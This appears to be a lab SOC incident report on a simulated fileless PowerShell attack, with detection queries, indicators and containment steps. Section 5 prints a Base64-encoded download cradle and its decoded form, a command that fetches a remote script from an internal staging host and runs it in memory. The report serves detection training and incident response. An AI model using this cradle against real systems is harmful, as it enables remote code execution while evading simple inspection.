# Incident Report — INC-2026-004 (True Positive / Escalated to SOC L2)

## 1. Ticket Header

| Field | Value |
| :--- | :--- |
| **Incident ID** | `INC-2026-004` |
| **Date / Time Detected** | `2026-12-09 13:40:43 UTC` |
| **Alert Name** | Suspicious Encoded PowerShell Execution & Fileless Payload Download |
| **Classification / Verdict** | **True Positive** |
| **Severity** | **HIGH** |
| **Status / Action** | **Escalated to SOC L2** |
| **Handled By** | SOC Analyst L1 |

---

## 2. Affected Asset & User

| Attribute | Value |
| :--- | :--- |
| **Hostname** | `WIN10` |
| **IP Address** | `192.168.56.101` |
| **User Account** | `WIN10\testuser` |
| **Log Sources Correlated** | Windows Security (`EventCode=4688`), Sysmon (`EventCode=1`, `EventCode=3`) |

---

## 3. Executive & Investigation Summary

On `2026-12-09` at `13:40:43 UTC`, telemetry from `WIN10` triggered an alert for obfuscated PowerShell execution. Cross-index correlation between Windows Security (`EventCode=4688`) and Sysmon (`EventCode=1` & `EventCode=3`) confirmed that an interactive `cmd.exe` process (`PID 188 / 0xbc`) spawned `powershell.exe` (`PID 7792 / 0x1e70`) with a Base64-encoded (`UTF-16LE`) command line (`-enc`).

Deobfuscation of the payload revealed a fileless download cradle (`Invoke-Expression` / `Net.WebClient.DownloadString`) fetching and executing a remote PowerShell script (`payload.ps1`) directly in RAM from staging server `192.168.56.104:8080`. The executed in-memory script subsequently spawned `whoami.exe` (`PID 1500`) to perform local user and host discovery.

**Severity Justification (HIGH):** Although the immediate child command performed basic reconnaissance (`whoami`), the attacker demonstrated live fileless remote code execution (RCE) with Base64 defense evasion and active external C2/staging connectivity, posing a high risk of immediate follow-on compromise.

---

## 4. Process Tree

```text
C:\Windows\System32\cmd.exe (PID: 188 / 0xbc)
└── C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe (PID: 7792 / 0x1e70)
    └── C:\Windows\System32\whoami.exe (PID: 1500)
```

---

## 5. Command Line & Payload Analysis

### Original Encoded Command Line
```powershell
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADUANgAuADEAMAA0ADoAOAAwADgAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA
```

### Decoded Command Line (Base64 UTF-16LE → UTF-8)
```powershell
IEX (New-Object Net.WebClient).DownloadString('[http://192.168.56.104:8080/payload.ps1](http://192.168.56.104:8080/payload.ps1)')
```

### Remote Script Content (`payload.ps1`)
```powershell
whoami; Write-Host "Simulated Fileless Payload Executed"
```

---

## 6. Splunk Evidence Queries

### Query 1 — Windows Security Process Creation (`EventCode=4688`)
```spl
index=windows EventCode=4688 "*-enc*"
| table _time, Domena_konta, Nazwa_konta, "Nazwa procesu twórcy", "Identyfikator procesu twórcy", Nazwa_nowego_procesu, Identyfikator_nowego_procesu, Wiersz_polecenia_procesu
```
*Confirmed `cmd.exe` (`0xbc` / `188`) spawned `powershell.exe` (`0x1e70` / `7792`) under `WIN10\testuser` at `2026-12-09T13:40:43.073+00:00`.*

### Query 2 — Sysmon Process, SHA256 Hash & Network Correlation (`EventCode=1` & `3`)
```spl
index=sysmon (EventCode=1 OR EventCode=3) (Image="*\\powershell.exe" OR ParentImage="*\\powershell.exe") Image!="*splunk-powershell.exe"
| sort _time
| table _time, EventCode, ParentProcessId, ParentImage, ProcessId, Image, CommandLine, DestinationIp, DestinationPort, Hashes
```
*Correlated process ancestry, SHA256 binary hashes, and outbound TCP traffic to `192.168.56.104:8080`, while filtering out benign `splunk-powershell.exe` forwarder activity.*

---

## 7. Indicators of Compromise (IoCs)

| Type | Indicator | Context / Handling Guidance |
| :--- | :--- | :--- |
| **IP Address (C2 / Staging)** | `192.168.56.104` | Block at perimeter/internal firewall and proxy |
| **Network Port** | `TCP/8080` | Unencrypted HTTP payload staging port |
| **Malicious URL** | `http://192.168.56.104:8080/payload.ps1` | Fileless PowerShell script retrieval endpoint |
| **Remote Filename** | `payload.ps1` | Executed in-memory via `IEX` |
| **SHA256 (`powershell.exe`)** | `9785001B0DCF755EDDB8AF294A373C0B87B2498660F724E76C4D53F9C217C7A3` | *Legitimate Windows LOLBin — forensic reference only; **do not** globally block* |
| **SHA256 (`whoami.exe`)** | `1D4902A04D99E8CCBFE7085E6315595FEE397449D386453F6C452AE40788743` | *Legitimate Windows LOLBin — forensic reference only; **do not** globally block* |

---

## 8. MITRE ATT&CK Mapping

| Technique ID | Technique Name | Tactic |
| :--- | :--- | :--- |
| `T1059.001` | Command and Scripting Interpreter: PowerShell | Execution |
| `T1027` | Obfuscated Files or Information | Defense Evasion |
| `T1105` | Ingress Tool Transfer | Command and Control |
| `T1033` | System Owner/User Discovery | Discovery |

---

## 9. Recommended Actions for SOC L2 (Containment & DFIR)

1. **Host Network Isolation:** Immediately isolate `WIN10` (`192.168.56.101`) via EDR/network controls to prevent lateral movement or secondary payload delivery.
2. **Network Blocking:** Block outbound and inbound traffic to `192.168.56.104` (specifically `TCP/8080`) on firewalls and web proxies.
3. **Credential Containment:** Force password reset and invalidate active sessions/Kerberos/NTLM tokens for `WIN10\testuser`.
4. **DFIR & Persistence Hunting:** Perform live memory acquisition (volatile RAM forensics) and inspect `WIN10` for persistence mechanisms (Registry Run keys, Scheduled Tasks, WMI Event Subscriptions, Startup folders) and unauthorized account modifications.
